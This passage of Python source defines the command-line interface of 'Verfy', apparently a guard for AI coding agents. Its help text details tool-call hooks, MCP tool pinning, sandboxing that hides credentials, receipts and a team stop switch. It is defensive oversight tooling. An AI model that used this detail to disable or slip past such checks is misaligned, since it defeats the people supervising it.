    x.add_argument("state", choices=["on", "off"])
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_rules, rules_cmd="status")

    p = sub.add_parser("adaptive", help="what the guard learned on this machine, and sessions it is stricter with")
    ad = p.add_subparsers(dest="adaptive_cmd", metavar="action")
    x = ad.add_parser("status", help="settings, what was learned, and sessions under escalation (the default)")
    x.add_argument("--json", action="store_true")
    x = ad.add_parser("forget", help="forget a program (prog:NAME), a host (host:NAME), a package (pkg:npm:NAME), a session (session:ID) or all")
    x.add_argument("what")
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_adaptive, adaptive_cmd="status")

    p = sub.add_parser("log", help="Verfy's public transparency log: prove a receipt is in it, check it only grows")
    lg = p.add_subparsers(dest="log_cmd", metavar="action")
    x = lg.add_parser("prove", help="fetch and check the proof that Verfy's signed log holds a receipt")
    x.add_argument("receipt", help="a receipt hash (sha256:...) or a JSON file holding the receipt (- for standard input)")
    x.add_argument("--size", type=int, help="prove against the signed head of this size (default: the newest)")
    x.add_argument("--save", metavar="FILE", help="also write the proof to FILE, to check again later offline")
    x.set_defaults(fn=cmd_log_prove)
    x2 = lg.add_parser("watch", help="check the newest signed head extends every head this machine saw before")
    x2.set_defaults(fn=cmd_log_watch)
    x3 = lg.add_parser("cosign", help="be an independent witness: check the log, then cosign its checkpoint (C2SP tlog-cosignature)")
    x3.add_argument("--name", help="this witness's name (default verfy-witness/<your key id>)")
    x3.set_defaults(fn=cmd_log_cosign)
    for y in (x, x2, x3):
        y.add_argument("--url", default="https://verfy.dev/api/v1/log", help="the log (default: %(default)s)")
        y.add_argument("--key", help="Verfy's witness public key (base64url); default: read it from the log's site")
        y.add_argument("--json", action="store_true")
    x4 = lg.add_parser("cosigned", help="check a witness's cosignature on a checkpoint, offline")
    x4.add_argument("file", help="the cosigned checkpoint (what verfy log cosign wrote)")
    x4.add_argument("--witness", required=True, help="the witness's verifier key (name+id+key, as verfy log cosign printed it)")
    x4.set_defaults(fn=cmd_log_cosigned)

    p = sub.add_parser("incident", help="one file with the evidence for a stretch of an agent's work, and checking it")
    ic = p.add_subparsers(dest="incident_cmd", metavar="action")
    x = ic.add_parser("export", help="pack every receipt in a time window as one unbroken run of the chain")
    x.add_argument("--since", help="ISO 8601 start, such as 2026-11-16T09:00:00Z (default: the first receipt)")
    x.add_argument("--until", help="ISO 8601 end (default: the last receipt)")
    x.add_argument("--agent", help="span this agent's first to last receipt in the window")
    x.add_argument("--note", help="a line saying what the pack is about")
    x.add_argument("--prove", action="store_true", help="add Verfy's transparency-log proof for each receipt")
    x.add_argument("--attest", action="store_true", help="add Verfy Cloud's signed statement of which receipts it holds (enrolled machines)")
    x.add_argument("--url", default="https://verfy.dev/api/v1/log", help="the log for --prove (default: %(default)s)")
    x.add_argument("-o", "--output", default="incident.json", help="where to write it (- for standard output; default: %(default)s)")
    x.set_defaults(fn=cmd_incident_export)
    x = ic.add_parser("verify", help="check a pack: signatures, no gaps, and its log proofs")
    x.add_argument("file", help="the pack (or - for standard input)")
    x.add_argument("--key", help="Verfy's witness public key (base64url) for the log proofs")
    x.add_argument("--offline", action="store_true", help="do not fetch the witness keys; log proofs are then not checked")
    x.add_argument("--json", action="store_true")
    x.set_defaults(fn=cmd_incident_verify)

    p = sub.add_parser("deal", help="two-party records: check a deal both agents signed, or hash a payment mandate")
    dl = p.add_subparsers(dest="deal_cmd", metavar="action")
    x = dl.add_parser("verify", help="check both signatures, the terms and the link between the two receipts")
    x.add_argument("file", help="the deal JSON (or - for standard input)")
    x.add_argument("--json", action="store_true")
    x.add_argument("--online", action="store_true", help="also ask Verfy Cloud when each side reached it (verifier key in VERFY_VERIFIER_KEY)")
    x.add_argument("--url", default="https://verfy.dev", help="Verfy Cloud for --online (default: %(default)s)")
    x.set_defaults(fn=cmd_deal_verify)
    x = dl.add_parser("hash", help="the mandate_sha256 a payment receipt names for this JSON document")
    x.add_argument("file")
    x.set_defaults(fn=cmd_deal_hash)

    p = sub.add_parser("lock", help="Verfy Lock: pinned MCP tool definitions and drift")
    lk = p.add_subparsers(dest="lock_cmd", metavar="action")
    x = lk.add_parser("status", help="locked vs last seen digests (exit 2 on drift)")
    x.add_argument("server", nargs="?")
    x.add_argument("--lock")
    x.add_argument("--json", action="store_true")
    x.set_defaults(fn=cmd_lock_status)
    x = lk.add_parser("diff", help="show what changed in a server's tool definitions")
    x.add_argument("server")
    x.add_argument("--tool", action="append")
    x.add_argument("--lock")
    x.set_defaults(fn=cmd_lock_diff)
    x = lk.add_parser("approve", help="review the diff and accept new or changed definitions")
    x.add_argument("server")
    x.add_argument("--tool", action="append")
    x.add_argument("--yes", action="store_true", help="approve without the interactive prompt (after reviewing the diff)")
    x.add_argument("--lock")
    x.set_defaults(fn=cmd_lock_approve)
    x = lk.add_parser("add", help="lock the tools in a saved tools/list answer")
    x.add_argument("file")
    x.add_argument("--server", required=True)
    x.add_argument("--lock")
    x.set_defaults(fn=cmd_lock_add)
    x = lk.add_parser("check", help="read the tools of the servers in an MCP config (stdio and remote) and compare them with verfy.lock (for CI)")
    x.add_argument("--config", default=".mcp.json", help="MCP config with the servers to check (default .mcp.json)")
    x.add_argument("--lock", default="verfy.lock", help="lock file to compare with (default ./verfy.lock)")
    x.add_argument("--server", action="append", help="only check this server (repeatable)")
    x.add_argument("--update", action="store_true", help="show every change and write the current definitions to the lock")
    x.add_argument("--yes", action="store_true", help="with --update: write without the interactive prompt (after reviewing)")
    x.add_argument("--timeout", type=float, default=60.0)
    x.add_argument("--json", action="store_true")
    x.add_argument("--sarif", metavar="FILE", help="also write the result as SARIF 2.1.0, for GitHub code scanning")
    x.add_argument("--require-pinned", action="store_true", help="exit 1 when a server is started with no exact package version")
    x.set_defaults(fn=cmd_lock_check)
    x = lk.add_parser("pin", help="give every npx/uvx/pipx server in a config an exact package version (from verfy.lock, else the latest)")
    x.add_argument("--config", default=".mcp.json", help="MCP config to pin (default .mcp.json)")
    x.add_argument("--lock", default="verfy.lock", help="lock file to take versions from (default ./verfy.lock)")
    x.add_argument("--server", action="append", help="only pin this server (repeatable)")
    x.add_argument("--write", action="store_true", help="save the change (a backup is kept)")
    x.set_defaults(fn=cmd_lock_pin)
    x = lk.add_parser("rollback", help="go back to a release whose tools match the lock: starts it to prove it, then pins it in the config")
    x.add_argument("server")
    x.add_argument("--to", metavar="VERSION", help="the package version (default: the version recorded when the server was locked)")
    x.add_argument("--config", default=".mcp.json", help="MCP config of the server (default .mcp.json)")
    x.add_argument("--lock", default="verfy.lock", help="lock file to compare with (default ./verfy.lock)")
    x.add_argument("--write", action="store_true", help="save the change (a backup is kept)")
    x.add_argument("--timeout", type=float, default=60.0)
    x.set_defaults(fn=cmd_lock_rollback)
    x = lk.add_parser("files", help="pin the files an agent loads (CLAUDE.md, AGENTS.md, rules, skills, commands, hooks, plugins)")
    x.add_argument("--user", action="store_true", help="files in your home folder (user instructions, skills, installed plugins), pinned in ~/.verfy/agent-files.lock")
    x.add_argument("--update", action="store_true", help="review the changes and write them to the lock")
    x.add_argument("--yes", action="store_true", help="with --update: write without asking (CI or scripts)")
    x.add_argument("--lock", default="verfy.lock", help="project lock file (default ./verfy.lock)")
    x.add_argument("--root", help="repository folder (default: the current folder)")
    x.add_argument("--all", action="store_true", help="also list files that did not change")
    x.add_argument("--json", action="store_true")
    x.set_defaults(fn=cmd_lock_files)

    x = lk.add_parser("verify", help="check that verfy.lock is well formed and untampered")
    x.add_argument("--lock")
    x.set_defaults(fn=cmd_lock_verify)

    p = sub.add_parser("import", help="read findings from Snyk Agent Scan (--json) or Cisco MCP Scanner (--format raw)")
    p.add_argument("file", help="the other scanner's JSON output")
    p.add_argument("--format", choices=["auto", "snyk", "cisco"], default="auto")
    p.add_argument("--save", action="store_true", help="keep the findings so the Verfy gateway hides tools rated high")
    p.add_argument("--json", action="store_true")
    p.set_defaults(fn=cmd_import)

    p = sub.add_parser("doctor", help="check this machine's setup: hooks, key, receipts, verfy.lock (changes nothing)")
    p.add_argument("--ledger")
    p.add_argument("--lock", help="lock file to look at (default ./verfy.lock)")
    p.add_argument("--live", action="store_true", help="also run each installed hook as its agent does, with a harmless and a destructive call")
    p.set_defaults(fn=cmd_doctor)

    p = sub.add_parser("self-verify", help="check that this verfy is the one verfy-dev/verfy published: install record, PyPI wheel, provenance attestation")
    p.set_defaults(fn=cmd_self_verify)

    p = sub.add_parser("posture", help="risky settings in each agent's own config (bypass modes, hooks switched off, no sandbox); --fix shows the edits that take them away")
    p.add_argument("--json", action="store_true")
    p.add_argument("--fix", action="store_true", help="show the smallest edit that takes each finding away (one key set or removed); nothing is changed without --write")
    p.add_argument("--write", action="store_true", help="with --fix: make the edits; the old file is kept next to each one")
    p.add_argument("--min", choices=["low", "medium", "high"], default="low", help="with --fix: only findings at this severity or above (default: all)")
    p.set_defaults(fn=cmd_posture)

    p = sub.add_parser("mcp", help="run Verfy as an MCP server on stdio: read-only checks an agent can ask for (a command, a config, tool definitions, receipts)")
    p.set_defaults(fn=cmd_mcp)

    p = sub.add_parser("report", help="write one HTML page about this computer: guarded agents, risky settings, MCP servers, the lock and the receipts")
    p.add_argument("--out", default="verfy-report.html", help="where to write it (default ./verfy-report.html)")
    p.add_argument("--lock", help="lock file to look at (default ./verfy.lock)")
    p.add_argument("--json", action="store_true", help="print the data instead of writing the page")
    p.add_argument("--open", action="store_true", help="open the page in the browser")
    p.set_defaults(fn=cmd_report)

    p = sub.add_parser("setup", help="set Verfy up for every coding agent found here at once: hooks and MCP gateway")
    p.add_argument("--write", action="store_true", help="make the changes (without it, only show them); a backup of every file is kept")
    p.add_argument("--project", action="store_true", help="this project's files (.claude, .codex, .gemini, .github/hooks, .mcp.json ...) instead of your home folder")
    p.add_argument("--agent", action="append", choices=[a.key for a in agentlib.AGENTS], help="only this agent, even if it was not found (repeat for more)")
    p.add_argument("--contain-servers", dest="contain_servers", action="store_true",
                   help="start each local MCP server inside this system's sandbox: writes kept to the project, connections through Verfy's proxy (verfy proxy --contain)")
    p.add_argument("--watch-servers", dest="watch_servers", action="store_true",
                   help="start each local MCP server under the watch too, so every program a server starts is checked (verfy proxy --watch)")
    p.add_argument("--hooks-only", action="store_true", help="add the hooks and leave the MCP configs as they are")
    p.add_argument("--refresh", action="store_true", help="write the hook again only in the agents that have it now, as `verfy update` does (0.84.0)")
    p.add_argument("--no-daemon", dest="no_daemon", action="store_true", help="leave the hook daemon off (verfy hookd): each hook call then starts Verfy itself")
    p.add_argument("--system", action="store_true", help="put the Claude Code and Cursor hooks in machine-wide files that an agent running as you cannot change (needs administrator rights or sudo)")
    p.add_argument("--undo", action="store_true", help="take Verfy out again: its hooks, the gateway in front of MCP servers and the sandboxed terminal; everything else in those files, and your key and receipts, stay (shows the changes; --write makes them)")
    p.add_argument("--sandbox-terminal", choices=["on", "off"], help="make the terminal of VS Code, Cursor and Windsurf open inside the sandbox, so their AI agents' commands run there (on Windows through WSL2; nothing changes if the sandbox is not installed)")
    p.set_defaults(fn=cmd_setup)

    p = sub.add_parser("hook", help="the hook an agent runs before each tool call (pre-tool-use is Claude Code's), or `hook install`")
    p.add_argument("event", choices=[*hooks.AGENTS, "post-tool-use", "install"])
    which = p.add_mutually_exclusive_group()
    which.add_argument("--cursor", action="store_true", help="install Cursor's hook into ~/.cursor/hooks.json")
    which.add_argument("--codex", action="store_true", help="install Codex CLI's hook into ~/.codex/hooks.json")
    which.add_argument("--gemini", action="store_true", help="install Gemini CLI's hook into ~/.gemini/settings.json")
    which.add_argument("--copilot", action="store_true", help="install GitHub Copilot's hook (CLI and VS Code) into ~/.copilot/hooks/verfy.json ($COPILOT_HOME/hooks when set)")
    which.add_argument("--windsurf", action="store_true", help="install the hook of Windsurf releases before Devin Desktop into ~/.codeium/windsurf/hooks.json")
    which.add_argument("--devin", action="store_true", help="install the hook of Devin Desktop (Windsurf's new name) and Devin CLI into ~/.config/devin/config.json")
    which.add_argument("--qwen", action="store_true", help="0.83.0: install Qwen Code's hook into ~/.qwen/settings.json")
    which.add_argument("--droid", action="store_true", help="0.83.0: install Factory Droid's hook into ~/.factory/settings.json")
    which.add_argument("--augment", action="store_true", help="0.83.0: install Augment's hook into ~/.augment/settings.json")
    which.add_argument("--opencode", action="store_true", help="0.83.0: install Verfy's plugin for opencode (and Kilo) into ~/.config/opencode/plugin/verfy.js")
    which.add_argument("--kiro", action="store_true", help="0.83.0: install Kiro's hook (also Amazon Q Developer CLI, now Kiro CLI) into ~/.kiro/hooks/verfy.json")
    which.add_argument("--cline", action="store_true", help="0.83.0: install Verfy's plugin for Cline into ~/.cline/plugins/verfy.ts")
    which.add_argument("--amazonq", action="store_true", help="0.83.0: how to add Verfy's hook to an older Amazon Q Developer CLI agent")
    p.add_argument("--project", action="store_true", help="install into this project (./.claude, ./.cursor, ./.codex, ./.gemini, ./.github/hooks or ./.windsurf) instead of your home folder")
    p.add_argument("--write", action="store_true", help="save the settings change (a backup is kept)")
    p.set_defaults(fn=cmd_hook)

    p = sub.add_parser("run", help="run a command inside the sandbox runtime (`srt`, macOS, Linux, Windows through WSL2) or under Linux Landlock write limits")
    p.add_argument("--sandbox", action="store_true", help="run inside the sandbox runtime, with settings from your policy (without srt: this system's own sandbox)")
    p.add_argument("--srt-only", dest="srt_only", action="store_true", help="with --sandbox: refuse to run when srt is not installed, instead of using this system's own sandbox")
    p.add_argument("--landlock", action="store_true", help="Linux: the kernel lets the command write only in this folder, the temporary folders and --allow-write paths")
    p.add_argument("--native-sandbox", action="store_true",
                   help="the operating system's own limits, without the sandbox runtime: on Linux --landlock; on Windows the command runs at low "
                        "integrity in a job object, may write only in this folder, its temporary folder and --allow-write paths, cannot read "
                        "the credential folders, and cannot change verfy.lock, the policy, .mcp.json, the agents' folders or git hooks")
    p.add_argument("--appcontainer", action="store_true",
                   help="Windows (0.63.0): run it in an AppContainer: the kernel lets it write only in this folder and --allow-write paths, "
                        "read none of your own folders, and connect nowhere; no administrator needed")
    p.add_argument("--allow-net", dest="allow_net", action="store_true", help="with --appcontainer: let it connect (the internetClient capability)")
    p.add_argument("--isolate", action="store_true",
                   help="0.64.0: the same limits on every system, held by its kernel: writes only here, the credential folders unreadable, "
                        "connections only through Verfy's proxy (none on Windows), every program it starts checked (`verfy enforce parity`)")
    p.add_argument("--no-exec-new", dest="no_exec_new", action="store_true",
                   help="0.66.0: a program whose file was written or changed while the command runs is refused before it starts "
                        "(Linux with --watch, Windows with --appcontainer; --isolate does it there)")
    p.add_argument("--snapshot", action="store_true",
                   help="0.69.0: keep this whole folder before the command starts (cloned where the file system can), so "
                        "`verfy undo` puts back everything it changed, also files it wrote without naming them; up to 20,000 files and 2 GB")
    p.add_argument("--no-run-new", dest="no_run_new", action="store_true",
                   help="0.67.0, with --watch: a script written during the run is not run by an interpreter either (python new.py); "
                        "refused before it runs on Linux, stopped within about 50 ms on Windows and macOS")
    p.add_argument("--allow-exec-new", dest="allow_exec_new", action="store_true",
                   help="with --isolate: let programs built during the run start (cargo test, make check and the like need it)")
    p.add_argument("--no-exec-temp", dest="no_exec_temp", action="store_true",
                   help="0.65.0, with --landlock or --native-sandbox: no program may start from a temporary folder or Downloads (--isolate and --appcontainer do this already)")
    p.add_argument("--allow-exec-temp", dest="allow_exec_temp", action="store_true",
                   help="with --isolate or --appcontainer: let programs start from the temporary folders (go run and some build tools need it)")
    p.add_argument("--hide-secrets", dest="hide_secrets", action="store_true",
                   help="0.64.0, with --landlock or --native-sandbox: the credential folders (~/.ssh, ~/.aws, ~/.verfy, ...) cannot be read")
    p.add_argument("--agent", action="store_true", help="the command is an agent with the Verfy hook (claude, codex, gemini or copilot): open Verfy's folder and what that agent needs to start")
    p.add_argument("--container", metavar="IMAGE", help="run it in a throwaway Docker or Podman container: no network, read-only root, no capabilities, this folder at /work the only place it writes")
    p.add_argument("--container-network", dest="container_network", choices=["none", "bridge"], default="none", help="with --container: none (default) or bridge")
    p.add_argument("--exec-allow", dest="exec_allow", action="append", default=[], metavar="PROGRAM",
                   help="with --native-sandbox on macOS: a program it may start besides the command itself (repeat); any other is refused before it runs")
    p.add_argument("--max-processes", dest="max_processes", type=int, metavar="N",
                   help="with --native-sandbox on Windows or --container: at most N processes at once; 1 lets the command start no other program (refused before it runs)")
    p.add_argument("--allow-host", action="append", default=[], metavar="HOST", help="a host it may reach, on top of network.allow in your policy (repeat for more)")
    p.add_argument("--allow-env", action="append", default=[], metavar="NAME", help="an environment variable it may read, on top of PATH, HOME and the other basics (repeat for more)")
    p.add_argument("--allow-write", action="append", default=[], metavar="PATH", help="a path it may write to, on top of this folder (repeat for more)")
    p.add_argument("--proxy", action="store_true", help="send the command's connections through Verfy's proxy, which checks each host against the policy; with --landlock (Linux 6.7+) the kernel lets it connect nowhere else")
    p.add_argument("--allow-port", action="append", default=[], type=int, metavar="PORT", help="with --landlock --proxy: a TCP port it may also connect to directly, on any host (repeat for more)")
    p.add_argument("--watch", action="store_true",
                   help="Linux: check every program the command starts (each execve) against the policy before it runs, and refuse what "
                        "it denies; alone or with --landlock and --proxy")
    p.add_argument("--on-ask", choices=["deny", "allow"], default="deny",
                   help="with --proxy or --watch: what the policy would ask about is refused (default) or let through and recorded")
    p.add_argument("--policy")
    p.add_argument("--print", action="store_true", help="print the sandbox settings and stop")
    p.set_defaults(fn=cmd_run)

    p = sub.add_parser("launch", help="start an agent (codex, gemini, claude, ...) so every program it starts is checked too, not only its tool calls")
    p.add_argument("--policy", help="a policy file to read instead of the one in force")
    p.add_argument("agent_cmd", nargs=argparse.REMAINDER, help="the agent and its arguments")
    p.set_defaults(fn=cmd_launch)

    p = sub.add_parser("sandbox", help="check Claude Code's sandbox settings, and add what is missing")
    sb = p.add_subparsers(dest="sandbox_cmd", metavar="action", required=True)
    x = sb.add_parser("status", help="report what the settings leave open (exit 1 if anything)")
    x.add_argument("--policy")
    x.add_argument("--json", action="store_true")
    x.set_defaults(fn=cmd_sandbox_status)
    x = sb.add_parser("install", help="install Anthropic's sandbox runtime (srt) with npm, so --sandbox limits reading and hosts too")
    x.add_argument("--yes", action="store_true", help="do not ask first")
    x.set_defaults(fn=cmd_sandbox_install)
    x = sb.add_parser("sync", help="turn the sandbox on, close the retry outside it, block credentials and allow your policy's hosts")
    x.add_argument("--project", action="store_true", help="./.claude/settings.json instead of ~/.claude/settings.json")
    x.add_argument("--policy")
    x.add_argument("--write", action="store_true", help="save the change (a backup is kept)")
    x.set_defaults(fn=cmd_sandbox_sync)

    p = sub.add_parser("sync", help="upload new receipts to Verfy Cloud (same as `verfy team sync`)")
    p.add_argument("--ledger")
    p.add_argument("--key")
    p.add_argument("--allow-args", action="store_true", help="also upload receipts that contain tool arguments")
    p.set_defaults(fn=cmd_sync)

    p = sub.add_parser("team", help="Verfy Cloud for your team: enroll, sync, pull policy and locks, propose lock updates")
    tm = p.add_subparsers(dest="team_cmd", metavar="action")
    x = tm.add_parser("enroll", help="register this device's public key with your team")
    x.add_argument("--url", required=True, help="the Verfy Cloud address, https://verfy.dev")
    x.add_argument("--code", help="one-time enrollment code from Dashboard > Devices")
    x.add_argument("--name", help="device name shown in the dashboard")
    x.add_argument("--key")
    x.set_defaults(fn=cmd_team_enroll)
    x = tm.add_parser("status", help="show enrollment and upload state")
    x.set_defaults(fn=cmd_team_status)
    x = tm.add_parser("auto-sync", help="upload receipts on their own (at most every 5 minutes) or only with `verfy sync`")
    x.add_argument("state", choices=["on", "off"])
    x.set_defaults(fn=cmd_team_auto_sync)
    x = tm.add_parser("sync", help="upload new receipts")
    x.add_argument("--ledger")
    x.add_argument("--key")
    x.add_argument("--allow-args", action="store_true")
    x.set_defaults(fn=cmd_sync)
    x = tm.add_parser("pull", help="fetch the team policy and team-approved locks")
    x.add_argument("--lock")
    x.set_defaults(fn=cmd_team_pull)
    x = tm.add_parser("stop-check", help="ask Verfy Cloud whether the team stopped every agent (the hook does this in the background)")
    x.set_defaults(fn=cmd_team_stop_check)
    x = tm.add_parser("propose", help="ask team admins to approve a changed tool definition")
    x.add_argument("server")
    x.add_argument("tool")
    x.set_defaults(fn=cmd_team_propose)
    x = tm.add_parser("registry", help="Verfy Registry: has anyone else seen these tool definitions? (report | lookup)")
    x.add_argument("action", choices=["report", "lookup"], help="report: send this team's pins (SHA-256 only, no names); lookup: how many teams saw each pin")
    x.add_argument("--lock", help="verfy.lock to read (default ./verfy.lock, else ~/.verfy/verfy.lock)")
    x.add_argument("--json", action="store_true")
    x.set_defaults(fn=cmd_team_registry)

    p = sub.add_parser("demo", help="see the gateway block a poisoned tool and risky calls")
    p.set_defaults(fn=cmd_demo)
    _no_abbreviations(ap)
    return ap


def _no_abbreviations(parser: argparse.ArgumentParser) -> None:
    """0.51.0: no command takes a long option shortened (`--fo` for `--force`). The guard reads a command as written;
    an option it does not know by its full name must not run as another one."""
    parser.allow_abbrev = False
    for action in parser._actions:  # noqa: SLF001 - argparse keeps its subcommands here
        if isinstance(action, argparse._SubParsersAction):  # noqa: SLF001
            for sub in action.choices.values():
                _no_abbreviations(sub)


def main(argv: list[str] | None = None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    cmd_after = None
    if "--" in argv:
        i = argv.index("--")
        argv, cmd_after = argv[:i], argv[i + 1:]
    ap = build_parser()
    args = ap.parse_args(argv)
    args.cmd = cmd_after
    if not hasattr(args, "fn"):
        if getattr(args, "command_name", None) in ("ledger", "lock", "team", "scitt", "witness", "deal", "log", "incident", "adaptive", "rules",
                                                   "breakglass", "timestamp", "disclose", "export"):
            ap.parse_args([args.command_name, "--help"])
        if not argv:
            print(START)  # a first run: three steps, not forty commands
            return 0
        ap.print_help()
        return 0
    from . import policyseal
    seal_before = policyseal.snapshot()
    try:
        code = args.fn(args)
        # 0.80.0: a policy file one of Verfy's commands changed while it ran is sealed as Verfy's own (policyseal.py)
        policyseal.reseal_changed(seal_before)
    except BrokenPipeError:
        return 0
    except (FileNotFoundError, PermissionError) as e:
        what = "no such file" if isinstance(e, FileNotFoundError) else "not allowed to open"
        name = f"verfy {args.command_name}" if getattr(args, "command_name", None) else "verfy"
        print(f"{name}: {what}: {e.filename}" if getattr(e, "filename", None) else f"{name}: {e}", file=sys.stderr)
        return 3
    except teamlib.TeamError as e:
        print(f"verfy: {e}", file=sys.stderr)
        return 4
    except locks.LockError as e:
        print(f"verfy: {e}", file=sys.stderr)
        return 2
    except RecordError as e:
        print(f"verfy {args.command_name}: {e}", file=sys.stderr)
        return 3
    except (ValueError, KeyError, TypeError, AttributeError, OSError, RecursionError) as e:
        if os.environ.get("VERFY_DEBUG"):
            raise
        print(f"verfy: could not read that input ({type(e).__name__}: {str(e)[:200]}). VERFY_DEBUG=1 shows more.", file=sys.stderr)
        return 3
    # the opt-in daily update check: only for commands a person types, never the hook, gateway or sync
    if args.command_name in AUTO_UPDATE_AFTER and sys.stderr.isatty() and not os.environ.get("CI"):
        line = updates.maybe_auto(verfy_home(), __version__)
        if line:
            print(line, file=sys.stderr)
    return code


AUTO_UPDATE_AFTER = {"init", "setup", "key", "scan", "check", "wrap", "ledger", "verify", "scitt", "lock", "team", "demo"}


if __name__ == "__main__":
    sys.exit(main())
